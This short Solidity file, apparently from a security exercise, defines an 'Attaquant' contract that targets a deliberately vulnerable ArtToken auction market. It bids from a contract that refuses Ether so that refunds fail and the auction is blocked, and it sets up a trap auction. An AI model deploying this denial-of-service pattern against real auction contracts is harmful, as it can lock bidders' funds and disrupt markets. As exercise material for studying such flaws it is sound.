// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {ArtToken} from "./ArtToken_vulnerable.sol";

// No receive() function: this contract REFUSES Ether
contract Attaquant {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    // F8
    function bloquerEnchere(uint id) external payable {
        market.placerOffre{value: msg.value}(id);
    }

    // F9
    function piegerEnchere() external {
        uint id = market.creerOeuvre("piege", 10);
        market.lancerEnchere(id, 0, 1);
    }
}